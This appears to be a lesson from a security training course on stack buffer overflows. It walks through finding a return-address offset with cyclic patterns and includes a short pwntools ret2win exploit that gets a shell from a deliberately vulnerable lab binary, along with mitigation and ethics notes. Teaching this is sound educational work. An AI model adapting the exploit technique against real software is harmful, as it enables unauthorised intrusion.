---
title: Memory Corruption — Stack Buffer Overflow
status: draft
level: advanced
time: 150 min
created: 2026-12-20
prerequisites: [05-reverse-engineering/lessons/02-static-and-dynamic-analysis]
tools: [gdb, pwndbg, pwntools, python3, checksec]
lab-safe: yes
---

# Module D.03 — Memory Corruption (Stack Buffer Overflow)

> After this lesson you can explain how a stack buffer overflow overwrites the saved return address, find the exact offset, and redirect execution to a chosen address — demonstrated on the repo's `advanced_vuln`.

## 1. Concept

A **stack buffer overflow** happens when a program writes more data into a fixed-size stack buffer than it can hold (e.g. `strcpy` into a 64-byte array). The extra bytes spill over adjacent stack memory — including the **saved return address** that `ret` will jump to. Control that address and you control execution.

Analogy: the buffer is a short glass; pour too much and it overflows onto the note (the return address) sitting beside it. Overwrite that note with a new destination and the program "goes home" to wherever you wrote.

Stack layout (grows toward lower addresses; overflow writes toward higher):

```
[ buffer (64 bytes) ][ saved RBP (8) ][ saved return address (8) ][ ... ]
        ^ strcpy starts here ----------- overflow spills this way ----->
```

New terms (→ `01-docs/GLOSSARY.md`): **buffer overflow**, **saved return address**, **offset**, **cyclic/De Bruijn pattern**, **control of RIP**, **ret2win**.

## 2. Why it matters

- **Defender's view:** this is *why* `strcpy`/`gets`/`sprintf` are banned, why `-fstack-protector`, NX, and ASLR exist (D.04), and what a crash-to-`0x41414141` in a log really means.
- **Attacker's view:** the foundational control-flow-hijack primitive; everything in D.04–D.06 builds on "I can overwrite the return address."

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `checksec --file=BIN` | Confirm NX/canary/PIE (overflow is easiest with none) |
| `cyclic 200` (pwndbg) / `pwn cyclic 200` | Generate a pattern to find the offset |
| `cyclic -l 0xVALUE` | Convert the crashing bytes back to an offset |
| `nm BIN \| grep target` | Find the address to jump to |
| `p64(0xADDR)` (pwntools) | Pack an address little-endian for the payload |
| `r.sendline(payload)` | Deliver via pwntools |

## 4. Demonstration

Full worked exploit lives in [`../../14-documentation/writeups/01-buffer-overflow-advanced-vuln.md`](../../14-documentation/writeups/01-buffer-overflow-advanced-vuln.md). The essence, on `samples/advanced_vuln` (no canary, NX off, no PIE; `secret_function` at `0x401156`):

**Step 1 — confirm the bug and find the offset:**

```bash
checksec --file=samples/advanced_vuln     # No canary, No PIE
gdb -q samples/advanced_vuln
```

```text
pwndbg> cyclic 200
pwndbg> run aaaa...        # paste the pattern as argv[1]
Program received signal SIGSEGV
pwndbg> cyclic -l <bytes in RSP>     # -> offset = 72
```

**Step 2 — build the payload** (72 filler bytes, then the target address):

```python
#!/usr/bin/env python3
# exploit for samples/advanced_vuln — ret2win (lab only)
from pwn import *

OFFSET = 72
WIN    = 0x401156                 # secret_function (from nm)
payload = b"A" * OFFSET + p64(WIN)

io = process(["./samples/advanced_vuln", payload.decode("latin1")])
io.interactive()                  # secret_function runs system("/bin/sh")
```

```text
🎉 Congratulations! You found the secret function!
Flag: FLAG{buffer_overflow_master_2025}
$ id
```

What to notice:

- **Offset 72** = 64-byte buffer + 8 saved RBP (the exact number comes from the cyclic pattern, never guesswork).
- `p64(0x401156)` writes the address little-endian; this is a **ret2win** (jump to an existing function). With NX off you could instead inject shellcode; with protections on you need D.04–D.05.
- A real target rarely has a convenient `secret_function` — but the primitive (control the return address) is identical.

## 5. Hands-on practice

Target: *the repo's own `advanced_vuln` (and `vulnerable_no_protection`).*

1. `checksec` the binary; confirm no canary/PIE.
2. Find the offset with a cyclic pattern in GDB (don't guess).
3. `nm` the target address.
4. Write the pwntools exploit; land the shell/flag.
5. Rebuild the source with `-fstack-protector-all` and observe the overflow now being caught (leads into D.04).

## 6. Verification

- [ ] I confirmed the vulnerability and protections.
- [ ] I found the offset methodically (cyclic).
- [ ] I overwrote the return address with a chosen address.
- [ ] I triggered the win condition (flag/shell).

## 7. Check yourself

1. What exactly does the overflow overwrite to hijack control?
2. Why use a cyclic pattern instead of counting bytes by hand?
3. Why `p64` and little-endian?
4. Why did adding `-fstack-protector-all` stop the exploit?

(Answers at the bottom.)

## 8. Ethics and safety note

This is live exploitation. Only against binaries you compiled or CTF samples you're permitted to study — the repo's `samples/` are built for exactly this. Never run these against software you don't own, and never expose a vulnerable binary as a network service. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the offset, exploit script, and output to `exploits/buffer-overflow/`; the full writeup is in `14-documentation/writeups/`. Commit:

```bash
git add -A && git commit -m "rev-eng: add D.03 (memory corruption / stack overflow)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| No crash | Input too short / not reaching buffer | Increase length; confirm the vulnerable call path |
| Crash but no control | Wrong offset | Re-derive with `cyclic -l` on the exact bytes |
| Jumps but segfaults | Stack alignment (movaps) | Add a `ret` gadget before the target to align |
| "works in gdb, not outside" | Env differences shift stack | Match argv/env; disable ASLR for study (`setarch -R`) |

## Further reading

- Writeup 01 (full exploit); "Smashing the Stack for Fun and Profit"; pwntools tubes/packing docs; next: D.04.

## Answers

1. The saved return address on the stack, so `ret` jumps to an address you chose.
2. A cyclic pattern maps each position to unique bytes, so the crashing value gives the exact offset instantly — no trial and error.
3. x86-64 is little-endian, so addresses must be byte-reversed; `p64` packs an 8-byte address in that order.
4. The stack canary detects the overwrite of the guard value before `ret` and aborts the program.
